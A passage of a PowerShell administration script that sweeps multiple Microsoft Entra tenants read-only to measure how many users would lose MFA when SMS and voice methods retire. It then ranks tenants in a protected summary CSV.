            [PSCustomObject]$clone
        }
    }

    function New-SweepResultRow {
        # One shape for every result, so the sequential path, the parallel path, and the
        # failure path cannot drift into producing different columns.
        param($Label, $TenantId, [string]$Status, $Summary, [string]$ErrorMessage = '', [string]$TenantProfile = '')

        $get = {
            param($name)
            if ($null -eq $Summary) { return $null }
            $property = $Summary.PSObject.Properties[$name]
            if ($property) { return $property.Value }
            return $null
        }

        return [PSCustomObject][ordered]@{
            Customer                   = $Label
            # The Tenant Profile name only, never its path or contents: enough to say which
            # saved settings produced a row, and the key -Resume matches on in a Tenant Profile sweep.
            TenantProfile              = $TenantProfile
            TenantId                   = if ($Summary) { & $get 'TenantId' } else { $TenantId }
            Status                     = $Status
            RegistrationCampaignState  = if ($Summary) { & $get 'RegistrationCampaignState' } else { '' }
            PolicyMigrationState       = if ($Summary) { & $get 'PolicyMigrationState' } else { 'not-assessed' }
            # Whether this tenant's zeroes can be read as "not exposed".
            #
            # Anything short of migrationComplete means the legacy per-user MFA service
            # settings page still governs the tenant, and that page can hand out SMS and
            # voice through settings no API exposes. A preMigration tenant with no findings
            # has not been measured clean; it has been partially measured. Left undeclared,
            # it reads identically to a tenant that genuinely has nothing -- and the
            # documented estate workflow of opening only the non-zero rows skips it, which
            # is how it comes back as a February lockout ticket.
            AssessmentConfidence       = if (-not $Summary) { 'NotAssessed' }
                                         elseif (([string](& $get 'PolicyMigrationState')) -eq 'migrationComplete') { 'Complete' }
                                         else { 'LowerBound' }
            SmsPolicyState             = if ($Summary) { & $get 'SmsPolicyState' } else { '' }
            VoicePolicyState           = if ($Summary) { & $get 'VoicePolicyState' } else { '' }
            EnabledUsersAssessed       = & $get 'EnabledUsersAssessed'
            MigrationCandidates        = & $get 'MigrationCandidates'
            Critical                   = & $get 'Critical'
            High                       = & $get 'High'
            Moderate                   = & $get 'Moderate'
            Low                        = & $get 'Low'
            # The headline operational number, and the one that decides which tenants get
            # worked first: users holding a phone as their only method that satisfies MFA.
            # The assessment has computed it all along; it was never carried into the estate
            # view, so a sweep could not rank tenants by how many people actually get
            # stranded -- only by risk band, which counts a different population.
            BlockedAtRetirement        = & $get 'BlockedAtRetirement'
            BlockedAdminsAtRetirement  = & $get 'BlockedAdminsAtRetirement'
            # BlockedAtRetirement split by the date Microsoft gives each user: 2027-07-01
            # for active Global Administrators, 2027-02-01 for everyone else. External users
            # are not in either: they are ExternalPhoneOnly below. Blank when the tenant's Global Administrator read was incomplete, or the
            # tenant was assessed by a build that predates the split -- unknown, not zero.
            BlockedFromFeb1            = & $get 'BlockedFromFeb1'
            BlockedFromJul1            = & $get 'BlockedFromJul1'
            GlobalAdminDateComplete    = & $get 'GlobalAdminDateComplete'
            # External users whose only MFA is a phone. Reported apart from
            # BlockedAtRetirement because they cannot register a passkey in the tenant yet,
            # so the passkey campaign that clears the headline does not clear them. Blank
            # for a tenant assessed by a build that predates the split.
            ExternalPhoneOnly          = & $get 'ExternalPhoneOnly'
            PasswordlessCapableInScope = & $get 'PasswordlessCapableInScope'
            # Passkey adoption per tenant. Counted over every enabled user by the
            # assessment, not over its migration candidates, so the column compares
            # tenant to tenant without needing their candidate counts to match.
            UsersWithPasskey           = & $get 'UsersWithPasskey'
            UsersWithoutPasskey        = & $get 'UsersWithoutPasskey'
            # Who has MFA beyond SMS and voice, over every enabled user like the passkey pair.
            # Blank for a tenant assessed by a build that predates the counts.
            UsersWithSurvivingMfa      = & $get 'UsersWithSurvivingMfa'
            UsersWithoutSurvivingMfa   = & $get 'UsersWithoutSurvivingMfa'
            # How many users that tenant's campaign would target. Narrower than
            # UsersWithoutPasskey, which counts everyone without one: this counts only
            # those who also hold a retiring phone method, so it sizes the actual work.
            # The per-tenant file itself sits beside that tenant's ReportPath, which is
            # already a column, so the path is not duplicated here.
            CampaignCandidates         = & $get 'CampaignCandidates'
            # The wider rollout figure, and the omitted counts, which differ by file: a
            # privileged user with no phone method is held back from the no-passkey list
            # and was never a candidate for the campaign list.
            NoPasskeyNonprivileged     = & $get 'NoPasskeyNonprivileged'
            NoPasskeyPrivilegedOmitted = & $get 'NoPasskeyPrivilegedOmitted'
            CampaignPrivilegedOmitted  = & $get 'CampaignPrivilegedOmitted'
            NoPasskeyExternalOmitted   = & $get 'NoPasskeyExternalOmitted'
            CampaignExternalOmitted    = & $get 'CampaignExternalOmitted'
            # The Entra group import file sizes the rollout that can actually be enrolled:
            # licensed users only. The two left-off counts are what a technician resolves
            # first (assign a license, or find out why the license read failed). Blank, not 0,
            # when the file was withheld; the file itself sits beside ReportPath.
            CampaignGroupImportCount           = & $get 'CampaignGroupImportCount'
            CampaignGroupUnlicensedOmitted     = & $get 'CampaignGroupUnlicensedOmitted'
            CampaignGroupLicenseUnknownOmitted = & $get 'CampaignGroupLicenseUnknownOmitted'
            # Whether the two counts above can be trusted at all. A tenant whose role reads
            # failed publishes no targeting list, and its campaign columns read blank rather
            # than 0 -- so this column is what tells an estate reader which it is.
            PrivilegeDiscoveryComplete = & $get 'PrivilegeDiscoveryComplete'
            PrivilegeDiscoveryGaps     = & $get 'PrivilegeDiscoveryGaps'
            # Whether the tenant lets those users register at all. Blank when CA (or, for the
            # second, the strengths) could not be read -- never 0, which would read as clear.
            CaRegistrationBlockingEnabled    = & $get 'CaRegistrationBlockingEnabled'
            CaPhoneNotPasskeyStrengthEnabled = & $get 'CaPhoneNotPasskeyStrengthEnabled'
            OldestReportRowUtc         = & $get 'OldestReportRowUtc'
            # When this tenant was actually assessed, which is not the same as when the
            # summary file was written. -Resume copies a successful row forward verbatim
            # into a summary stamped with today's date, so without this column a tenant
            # assessed six weeks ago is indistinguishable from one assessed this morning --
            # in the CSV, and in the estate report that ranks customers from it. A stale
            # zero reads as "nobody is stranded here" long after it stopped being true.
            AssessmentTimeUtc          = & $get 'AssessmentTimeUtc'
            ReportPath                 = if ($Summary) { & $get 'OutputPath' } else { '' }
            Error                      = $ErrorMessage
        }
    }

    # Created private, level by level, rather than with New-Item and locked afterwards:
    # every tenant's exports land under this folder, and on Linux and macOS a plain
    # New-Item leaves it readable by other local users until something tightens it.
    # Here rather than at the top: it needs Protect-OutputFile, defined above.
    New-ProtectedDirectory -Path $ReportRoot -SkipAclHardening:$SkipAclHardening
    # Resume. Matching is on the customer label rather than the tenant ID, because a
    # successful row records the tenant GUID Graph reported, which will not equal the
    # verified domain the operator supplied. The label is what this script controls.
    $carriedForward = [System.Collections.Generic.List[object]]::new()
    if ($Resume) {
        $priorSummary = Get-ChildItem -LiteralPath $ReportRoot -Filter 'SweepSummary_*.csv' -File -ErrorAction SilentlyContinue |
            Sort-Object LastWriteTime -Descending | Select-Object -First 1

        if (-not $priorSummary) {
            Write-Warning 'No previous SweepSummary_*.csv found under -ReportRoot. Assessing every tenant.'
        }
        else {
            # Rows for the tenants being skipped are carried into this run's summary rather
            # than dropped. Without that, a resumed sweep writes a summary covering only the
            # tenants it touched, and the next resume re-assesses everything the first run
            # already finished.
            $completed = @{}
            foreach ($row in @(Import-Csv -LiteralPath $priorSummary.FullName)) {
                # A Tenant Profile sweep matches on the Tenant Profile name, a tenant-list sweep on the
                # customer label; each is the Key its targets were built with.
                $profileColumn = $row.PSObject.Properties['TenantProfile']
                $rowKey = if ($profileSweep) { if ($profileColumn) { [string]$profileColumn.Value } else { '' } } else { [string]$row.Customer }
                if ($row.Status -eq 'Success' -and $rowKey) { $completed[$rowKey] = $row }
            }

            $remaining = [System.Collections.Generic.List[object]]::new()
            foreach ($target in $targets) {
                $key = [string]$target.Key
                if ($completed.ContainsKey($key)) { $carriedForward.Add($completed[$key]) }
                else { $remaining.Add($target) }
            }

            Write-Host "Resuming from $($priorSummary.Name): $($carriedForward.Count) tenant(s) already succeeded and are carried forward." -ForegroundColor Cyan
            $targets = $remaining

            if ($targets.Count -eq 0) {
                Write-Host 'Every tenant in the list already succeeded in the previous sweep. Nothing left to assess.' -ForegroundColor Green
            }
        }
    }

    $mode = if ($ThrottleLimit -gt 1) { "$ThrottleLimit in parallel" } else { 'sequentially' }
    Write-Host "Sweeping $($targets.Count) tenant(s) $mode. Read-only." -ForegroundColor Cyan

    # Per-tenant job specs are built up front so both execution paths share identical
    # path handling, and so a bad label fails before any tenant is contacted.
    $jobs = [System.Collections.Generic.List[object]]::new()
    $index = 0
    foreach ($target in $targets) {
        $index++

        # Fixed, and checked for collisions, before -Resume could reorder the list.
        $safeLabel = [string]$target.FolderLabel
        $tenantDir = Join-Path $ReportRoot $safeLabel
        $csvPath = Join-Path $tenantDir "EntraSmsVoiceMigrationImpact_$runStamp.csv"

        $arguments = @{
            TenantId   = $target.TenantId
            OutputPath = $csvPath
        }
        if ($target.CertificateThumbprint) {
            # Tenant Profile sweep: this tenant's own app registration, already merged with the
            # sweep-wide values.
            $arguments.ClientId = $target.ClientId
            $arguments.CertificateThumbprint = $target.CertificateThumbprint
        }
        elseif ($useAppOnly -and -not $profileSweep) {
            $arguments.ClientId = $ClientId
            $arguments.CertificateThumbprint = $CertificateThumbprint
        }
        if ($IncludeUnaffected) { $arguments.IncludeUnaffected = $true }
        if ($HtmlReport) { $arguments.HtmlReport = $true }
        if ($profileSweep) {
            if ($target.ExcludeUpnPattern.Count -gt 0) { $arguments.ExcludeUpnPattern = $target.ExcludeUpnPattern }
        }
        elseif ($ExcludeUpnPattern) { $arguments.ExcludeUpnPattern = $ExcludeUpnPattern }
        if ($SkipLegacyPerUserMfa) { $arguments.SkipLegacyPerUserMfa = $true }
        if ($SkipAclHardening) { $arguments.SkipAclHardening = $true }
        # The customer label becomes the report heading and the ticket company, so every
        # artefact is client-ready without hand-editing after the sweep.
        $arguments.CustomerName = $target.Label
        if ($ExportTickets) {
            $arguments.ExportTickets = $true
            $arguments.MaxIndividualTickets = $MaxIndividualTickets
            # Ticket history lives per tenant folder rather than per dated run, so a
            # monthly sweep does not re-raise tickets already in somebody's queue.
            # A Tenant Profile that names its own history file keeps it there.
            $arguments.TicketHistoryPath = if ($target.TicketHistoryPath) { $target.TicketHistoryPath } else { Join-Path $tenantDir 'TicketHistory.json' }
        }

        $jobs.Add([PSCustomObject]@{
            Index     = $index
            Label     = $target.Label
            ConsoleLabel = ConvertTo-ConsoleSafeText ([string]$target.Label)
            TenantId  = $target.TenantId
            # Who a result row is about. Travels as one value so the four places that
            # write a row -- success and failure, sequential and parallel -- cannot drift.
            RowIdentity = @{ Label = $target.Label; TenantProfile = $target.TenantProfile; TenantId = $target.TenantId }
            TenantDir = $tenantDir
            Arguments = $arguments
        })
    }

    $results = [System.Collections.Generic.List[object]]::new()

    if ($ThrottleLimit -le 1) {
        foreach ($job in $jobs) {
            $rowIdentity = $job.RowIdentity
            Write-Host "`n[$($job.Index)/$($jobs.Count)] $(ConvertTo-ConsoleSafeText $job.Label)" -ForegroundColor Magenta
            $arguments = $job.Arguments

            try {
                # Fresh context per tenant. Belt and braces: the assessment does this too
                # on the app-only path, but interactive runs rely on this call.
                if (Get-Command -Name Disconnect-MgGraph -ErrorAction SilentlyContinue) {
                    Disconnect-MgGraph -ErrorAction SilentlyContinue | Out-Null
                }

                $summary = & $AssessmentScriptPath @arguments
                $results.Add((New-SweepResultRow @rowIdentity -Status 'Success' -Summary $summary))
            }
            catch {
                # One tenant failing must not end the sweep. Common causes are missing admin
                # consent and a tenant where the app registration was never deployed.
                Write-Warning "$($job.Label): $($_.Exception.Message)"
                $results.Add((New-SweepResultRow @rowIdentity -Status 'Failed' `
                            -Summary $null -ErrorMessage $_.Exception.Message))
            }
        }
    }
    else {
        # Each tenant is assessed in a child pwsh process. Runspace parallelism would be
        # faster to write and wrong: Microsoft.Graph.Authentication keeps the signed-in
        # context in process-wide state, so two concurrent Connect-MgGraph calls in one
        # process can serve one customer's token to another customer's report. That is the
        # exact failure this whole project is built to avoid, so the isolation boundary is
        # a process, not a thread.
        $pwshPath = if ($IsWindows) { Join-Path $PSHOME 'pwsh.exe' } else { Join-Path $PSHOME 'pwsh' }
        if (-not (Test-Path -LiteralPath $pwshPath)) { $pwshPath = 'pwsh' }

        # The handoff directory sits in the shared temp directory, so on a multi-user host
        # every local account can read it for as long as the sweep runs. What it holds is
        # not user rows, but it does name every customer being assessed, where their
        # evidence is being written, and which app registration is reading their tenant.
        # New-PrivateHandoffDirectory gives it an unguessable name, refuses anything already
        # there, and returns only once it is verifiably owner-only, so nothing is written
        # into it before then. It is removed in the finally below either way.
        $handoffRoot = New-PrivateHandoffDirectory -Parent ([System.IO.Path]::GetTempPath()) -SkipAclHardening:$SkipAclHardening

        $rowFunction = ${function:New-SweepResultRow}.ToString()
        $assessmentPath = (Resolve-Path -LiteralPath $AssessmentScriptPath).Path
        $total = $jobs.Count

        try {
            $parallelResults = $jobs | ForEach-Object -ThrottleLimit $ThrottleLimit -Parallel {
                ${function:New-SweepResultRow} = $using:rowFunction
                $job = $_
                $rowIdentity = $job.RowIdentity
                $handoff = $using:handoffRoot
                $exe = $using:pwshPath
                $assessment = $using:assessmentPath

                $paramPath = Join-Path $handoff "$($job.Index).params.json"
                $summaryPath = Join-Path $handoff "$($job.Index).summary.json"

                Write-Host "[$($job.Index)/$($using:total)] starting $($job.ConsoleLabel)" -ForegroundColor Magenta

                try {
                    $job.Arguments | ConvertTo-Json -Depth 5 | Set-Content -LiteralPath $paramPath -Encoding utf8

                    # Paths are embedded in the child command, so any apostrophe in an
                    # operator-supplied -ReportRoot must be doubled or it terminates the
                    # string early.
                    #
                    # Escaped by PowerShell's own routine rather than by doubling the ASCII
                    # apostrophe alone: PowerShell also ends a single-quoted string at the
                    # typographic quotes U+2018 to U+201B, so a folder named with a curly
                    # apostrophe -- what Word and many keyboards type -- broke the command.
                    $q = { param($p) "'" + [System.Management.Automation.Language.CodeGeneration]::EscapeSingleQuotedStringContent($p) + "'" }

                    $childCommand = @"
`$ErrorActionPreference = 'Stop'
`$splat = Get-Content -LiteralPath $(& $q $paramPath) -Raw | ConvertFrom-Json -AsHashtable
`$summary = & $(& $q $assessment) @splat
`$summary | ConvertTo-Json -Depth 6 | Set-Content -LiteralPath $(& $q $summaryPath) -Encoding utf8
"@

                    $stdErrPath = Join-Path $handoff "$($job.Index).stderr.txt"
                    $process = Start-Process -FilePath $exe -PassThru -Wait -NoNewWindow `
                        -RedirectStandardError $stdErrPath `
                        -ArgumentList @('-NoProfile', '-NoLogo', '-NonInteractive', '-Command', $childCommand)

                    if ($process.ExitCode -ne 0 -or -not (Test-Path -LiteralPath $summaryPath)) {
                        $stdErr = if (Test-Path -LiteralPath $stdErrPath) {
                            (Get-Content -LiteralPath $stdErrPath -Raw).Trim()
                        } else { '' }
                        if (-not $stdErr) { $stdErr = "Child process exited with code $($process.ExitCode) and wrote no summary." }
                        throw $stdErr
                    }

                    $summary = Get-Content -LiteralPath $summaryPath -Raw | ConvertFrom-Json
                    Write-Host "[$($job.Index)/$($using:total)] done $($job.ConsoleLabel)" -ForegroundColor Green
                    New-SweepResultRow @rowIdentity -Status 'Success' -Summary $summary
                }
                catch {
                    Write-Warning "$($job.Label): $($_.Exception.Message)"
                    New-SweepResultRow @rowIdentity -Status 'Failed' `
                        -Summary $null -ErrorMessage $_.Exception.Message
                }
            }

            foreach ($row in @($parallelResults)) { $results.Add($row) }
        }
        finally {
            # The handoff directory holds the splatted parameters and the summary counts.
            # Neither contains user rows, but both name the customer, so they do not linger.
            Remove-Item -LiteralPath $handoffRoot -Recurse -Force -ErrorAction SilentlyContinue
        }
    }

    # Carried-forward rows rejoin here so the summary always describes the whole tenant
    # list, not just the slice this invocation happened to assess.
    foreach ($row in $carriedForward) { $results.Add($row) }

    if ($results.Count -eq 0) { throw 'No tenants were assessed and nothing was carried forward.' }

    # Counts are cast before sorting. Rows assessed in this run carry integers, but rows
    # carried forward from a previous summary come back through Import-Csv as strings, and
    # a string sort puts "10" above "9".
    $asCount = {
        param($value)
        if ($null -eq $value -or $value -eq '') { return -1 }
        $parsed = 0
        if ([int]::TryParse([string]$value, [ref]$parsed)) { return $parsed }
        return -1
    }

    # Reading a row's own property is not enough. Rows carried forward by -Resume come back
    # through Import-Csv from a summary an older build wrote, so they carry whatever columns
    # that build emitted and nothing else. Asking one of them for a column added since
    # throws under StrictMode.
    $readColumn = {
        param($row, [string]$name)
        $property = $row.PSObject.Properties[$name]
        if ($property) { return $property.Value }
        return ''
    }

    # Triage order for the estate. Four keys, in this order:
    #   1. Failures first. A tenant that did not report is not a tenant with no findings.
    #   2. Then tenants whose results are a lower bound AND show nothing. This is the whole
    #      point of reading the policy migration state: their zeroes mean "not measured",
    #      not "not exposed". At the bottom they get skipped by the usual workflow of
    #      opening only the non-zero rows. Lower-bound tenants that do have findings are
    #      already ranked by those findings below, so this only lifts the silent ones.
    #   3. Then the count of people actually stranded at the retirement.
    #   4. Then the risk bands.
    $sorted = $results | Sort-Object `
        @{ Expression = { if ((& $readColumn $_ 'Status') -eq 'Failed') { 0 } else { 1 } }; Ascending = $true }, `
        @{ Expression = {
                $confidence = [string](& $readColumn $_ 'AssessmentConfidence')
                $findings = (& $asCount (& $readColumn $_ 'Critical')) + (& $asCount (& $readColumn $_ 'High'))
                if ($confidence -ne 'Complete' -and $findings -le 0) { 0 } else { 1 }
            }; Ascending = $true }, `
        @{ Expression = { & $asCount (& $readColumn $_ 'BlockedAtRetirement') }; Descending = $true }, `
        @{ Expression = { & $asCount (& $readColumn $_ 'BlockedFromFeb1') }; Descending = $true }, `
        @{ Expression = { & $asCount (& $readColumn $_ 'Critical') }; Descending = $true }, `
        @{ Expression = { & $asCount (& $readColumn $_ 'High') }; Descending = $true }

    $summaryPath = Join-Path $ReportRoot "SweepSummary_$runStamp.csv"

    # Every row is projected onto one canonical column list before export. Export-Csv takes
    # its header from the FIRST object it receives, so without this a single carried-forward
    # row from an older build sorting to the top silently drops the newer columns from all
    # ninety rows -- and because that truncated file then becomes the newest
    # SweepSummary_*.csv, the next -Resume reads the short schema and truncates again.
    # A value the row does not carry exports empty, which reads correctly as "this tenant
    # was never assessed on that field".
    $columns = @(
        'Customer', 'TenantProfile', 'TenantId', 'Status', 'AssessmentConfidence', 'RegistrationCampaignState',
        'PolicyMigrationState', 'SmsPolicyState', 'VoicePolicyState', 'EnabledUsersAssessed',
        'MigrationCandidates', 'Critical', 'High', 'Moderate', 'Low', 'BlockedAtRetirement',
        'BlockedAdminsAtRetirement', 'BlockedFromFeb1', 'BlockedFromJul1', 'GlobalAdminDateComplete',
        'ExternalPhoneOnly', 'PasswordlessCapableInScope',
        'UsersWithPasskey', 'UsersWithoutPasskey', 'UsersWithSurvivingMfa', 'UsersWithoutSurvivingMfa', 'NoPasskeyNonprivileged',
        'CampaignCandidates', 'NoPasskeyPrivilegedOmitted', 'CampaignPrivilegedOmitted',
        'NoPasskeyExternalOmitted', 'CampaignExternalOmitted',
        'CampaignGroupImportCount', 'CampaignGroupUnlicensedOmitted', 'CampaignGroupLicenseUnknownOmitted',
        'PrivilegeDiscoveryComplete', 'PrivilegeDiscoveryGaps',
        'CaRegistrationBlockingEnabled', 'CaPhoneNotPasskeyStrengthEnabled', 'OldestReportRowUtc',
        'AssessmentTimeUtc', 'ReportPath', 'Error'
    )

    # Same injection guard as the per-tenant exports: customer labels reach this file too.
    $guarded = foreach ($row in $sorted) {
        $clone = [ordered]@{}
        foreach ($name in $columns) { $clone[$name] = & $readColumn $row $name }
        [PSCustomObject]$clone | Protect-CsvInjection
    }
    # The estate summary is the single highest-value file here: it ranks every managed
    # customer by how many privileged accounts are about to lose MFA. So it is restricted
    # before it is written, not after, and renamed into place whole.
    Write-ProtectedFile -TargetPath $summaryPath -SkipAclHardening:$SkipAclHardening -Writer {
        param($Destination)
        $guarded | Export-Csv -LiteralPath $Destination -NoTypeInformation -Encoding utf8BOM
    }

    Write-Host "`n===== CROSS-TENANT SWEEP SUMMARY =====" -ForegroundColor Magenta
    $sorted | Format-Table @{ Name = 'Customer'; Expression = { ConvertTo-ConsoleSafeText ([string]$_.Customer) } }, Status, AssessmentConfidence, MigrationCandidates,
        BlockedAtRetirement, Critical, High, Moderate -AutoSize | Out-Host

    # Through $readColumn, like the sort and the export: a carried-forward row carries only
    # the columns the build that wrote it emitted, and asking it for a newer one throws
    # under StrictMode -- after every tenant has already been assessed.
    $failed = @($results | Where-Object { (& $readColumn $_ 'Status') -eq 'Failed' }).Count
    $succeeded = @($results | Where-Object { (& $readColumn $_ 'Status') -eq 'Success' })
    # Not $asCount: that returns -1 for a value it cannot read, which is deliberate as a
    # sort key -- it drops unknowns to the bottom -- and wrong as a summand. A carried-
    # forward row from a build that never wrote the column would otherwise subtract one
    # from the estate total and report fewer candidates than were actually found.
    $asTotal = {
        param($value)
        $parsed = 0
        if ([int]::TryParse([string]$value, [ref]$parsed)) { return $parsed }
        return 0
    }
    $totalCritical = ($succeeded | ForEach-Object { & $asTotal (& $readColumn $_ 'Critical') } | Measure-Object -Sum).Sum
    $totalCandidates = ($succeeded | ForEach-Object { & $asTotal (& $readColumn $_ 'MigrationCandidates') } | Measure-Object -Sum).Sum

    Write-Host "Tenants assessed: $($results.Count - $failed) of $($results.Count)" -ForegroundColor Cyan
    if ($carriedForward.Count -gt 0) {
        Write-Host "  of which carried forward from the previous sweep: $($carriedForward.Count)" -ForegroundColor Cyan
    }
    if ($failed -gt 0) { Write-Host "Tenants failed:   $failed (see Error column)" -ForegroundColor Red }
    Write-Host "Migration candidates across estate: $totalCandidates" -ForegroundColor Yellow
    Write-Host "Critical findings across estate:    $totalCritical" -ForegroundColor $(if ($totalCritical -gt 0) { 'Red' } else { 'Green' })
    Write-Host "Summary written to: $summaryPath" -ForegroundColor Green

    # Named individually rather than counted, because the action is per tenant: someone has
    # to open two portal pages in that specific tenant. A count tells nobody where to go.
    $lowerBound = @($succeeded | Where-Object { (& $readColumn $_ 'AssessmentConfidence') -eq 'LowerBound' })
    if ($lowerBound.Count -gt 0) {
        Write-Host "`n$($lowerBound.Count) tenant(s) reported a LOWER BOUND, not a clean bill of health." -ForegroundColor Yellow
        Write-Host 'Their authentication methods policy is not fully migrated, so the legacy per-user MFA service settings and legacy SSPR methods pages still govern them. Both can hand out SMS and voice through settings no API exposes, and the retirement covers SSPR too.' -ForegroundColor Yellow
        foreach ($row in $lowerBound) {
            $state = & $readColumn $row 'PolicyMigrationState'
            $blocked = & $readColumn $row 'BlockedAtRetirement'
            Write-Host "    - $(ConvertTo-ConsoleSafeText (& $readColumn $row 'Customer')) [$state] reported $blocked blocked at retirement" -ForegroundColor Yellow
        }
        Write-Host 'Check each one by hand in Entra admin center > Protection > Multifactor authentication > Additional cloud-based MFA settings, and Password reset > Authentication methods.' -ForegroundColor Yellow
    }

    # Told operators to act "before then" about a date already gone by, on every run, for
    # as long as the tool kept being used. The advice inverts once the date passes: before
    # it, moving users out of scope prevents the nudge; after it, the nudge has already
    # fired and the only remaining deadline is the hard cutoff. Once that passes too, there
    # is no deadline left to name: anyone still counted as blocked is stopped today.
    if ($sweepStart -lt [datetime]'2026-09-01') {
        Write-Host '2026-09-01 is the auto-enablement date. Move users out of SMS/voice AMP scope before then to prevent it.' -ForegroundColor Yellow
    }
    elseif ($sweepStart -lt [datetime]'2027-02-01') {
        Write-Host 'Passkey auto-enablement began on 2026-09-01: in-scope users are already being nudged to register. 2027-02-01 is the hard cutoff.' -ForegroundColor Yellow
    }
    else {
        Write-Host 'Microsoft-provided SMS and voice delivery was retired on 2027-02-01. Users counted as blocked at retirement cannot satisfy MFA with a phone today: work them first.' -ForegroundColor Yellow
    }
    Write-Host 'No tenant settings were changed.' -ForegroundColor Green

    $sorted
}
